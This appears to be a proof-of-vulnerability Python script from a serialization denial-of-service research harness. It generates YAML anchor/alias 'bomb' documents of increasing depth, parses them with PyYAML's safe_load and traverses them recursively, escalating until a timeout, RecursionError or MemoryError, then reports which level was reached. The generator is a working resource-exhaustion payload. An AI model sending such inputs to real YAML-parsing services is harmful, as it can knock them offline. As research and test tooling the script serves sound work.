#!/usr/bin/env python3

"""PoV — YAML/pypi/pyyaml / 03-alias-bomb  (TTT-informed).
TTT (results/ttt-analysis.txt): the TOPOLOGY flags composer.Composer.anchors and
serializer.Serializer.{anchors,serialized_nodes} as COLLECTION composites — the self-referential,
many-to-many node graph that YAML anchors/aliases build.
The classic YAML anchor/alias bomb: safe_load SHARES aliases (polynomial), but a downstream
  recursive traversal over the resulting many-to-many node graph is EXPONENTIAL (2^n) -> timeout.
  This is the SerialDoS combinatorial explosion the paper targets.
Escalates until RecursionError (StackOverflow analog) / MemoryError (OOM analog) / 60s watchdog
("timeout reached"). Per-level output matches the Java PoVs.  Run: python3 pov/main.py
"""

import os, sys, threading, time

import yaml

TIMEOUT_SECONDS = int(os.environ.get("TTT_TIMEOUT", "60"))

def generate(depth):
    n = max(2, depth)
    lines = ["a0: &a0 [x]"]
    for i in range(1, n):
        lines.append("a%d: &a%d [*a%d,*a%d]" % (i, i, i - 1, i - 1))
    lines.append("root: *a%d" % (n - 1))
    return ("\n".join(lines) + "\n").encode()

def consume(data):
    d = yaml.safe_load(data)            # shares aliases -> O(n) nodes
    def walk(o):                        # un-memoised recursive traversal -> 2^n visits
        if isinstance(o, list):
            for x in o: walk(x)
        elif isinstance(o, dict):
            for v in o.values(): walk(v)
    walk(d["root"])


_STATE = {"level": 0, "err": None, "err_level": 0, "err_phase": None, "err_stack": None, "success": False}


def _bounded_stack(e):
    """The exception's traceback bounded to 40 lines, so a deep-recursion trace can neither flood the
    log nor be shredded by run-all-povs' tail cap."""
    import traceback
    lines = "".join(traceback.format_exception(type(e), e, e.__traceback__)).splitlines()
    if len(lines) > 40:
        lines = lines[:40] + ["\t... ({} more line(s))".format(len(lines) - 40)]
    return "\n".join(lines)


def _record_error(phase, level, e):
    """Remember the FIRST caught exception so _report_end() can always re-emit it."""
    if _STATE["err"] is None:
        _STATE["err"] = type(e).__name__
        _STATE["err_level"] = level
        _STATE["err_phase"] = phase
        _STATE["err_stack"] = _bounded_stack(e)


def _report_end():
    # re-emitted at the very end so it ALWAYS survives run-all-povs' tail cap. Whenever ANY exception
    # occurred it is reported here -- as `other error:` if no level ever consumed cleanly (=> other-
    # error verdict), else as `note:` (verdict stays timeout/crash, but the exception is still shown).
    print("reached level {}".format(_STATE["level"]))
    if _STATE["err"] is not None:
        print("--- other exception stacktrace started here --- ")
        print("at input level {} ({})".format(_STATE["err_level"], _STATE["err_phase"]))
        print(_STATE["err_stack"])
        print("--- other exception stacktrace ends here --- ")
        if not _STATE["success"]:
            print("other error: {} (first seen at level {}, {})".format(_STATE["err"], _STATE["err_level"], _STATE["err_phase"]))
        else:
            print("note: {} first seen at level {} ({}); earlier level(s) consumed cleanly".format(_STATE["err"], _STATE["err_level"], _STATE["err_phase"]))
    sys.stdout.flush()


def _watchdog():
    time.sleep(TIMEOUT_SECONDS); print("timeout reached"); _report_end(); sys.stdout.flush(); os._exit(3)


def main():
    threading.Thread(target=_watchdog, name="timeout", daemon=True).start()
    reported = set()
    depth = 1
    while True:
        _STATE["level"] = depth
        print("input at level {} started".format(depth)); sys.stdout.flush()
        phase = "generation"
        try:
            t0 = time.perf_counter_ns(); data = generate(depth); t1 = time.perf_counter_ns()
            phase = "consumption"
            consume(data); t2 = time.perf_counter_ns()
            _STATE["success"] = True
            print("input at level {:,} is {:,} bytes, generated in {:,}ms and consumed in {:,}ms".format(
                depth, len(data), (t1 - t0) // 1000, (t2 - t1) // 1000)); sys.stdout.flush()
        except (RecursionError, MemoryError):
            raise
        except Exception as e:
            # benign per-depth exception in generation OR consumption: capture the first one and print
            # a BOUNDED traceback once per distinct type (marker-wrapped, tagged with the level).
            _record_error(phase, depth, e)
            if type(e).__name__ not in reported:
                reported.add(type(e).__name__)
                print("--- other exception stacktrace started here --- ")
                print("at input level {} ({})".format(depth, phase))
                print(_bounded_stack(e))
                print("--- other exception stacktrace ends here --- ")
                sys.stdout.flush()
        depth += 1


if __name__ == "__main__":
    main()
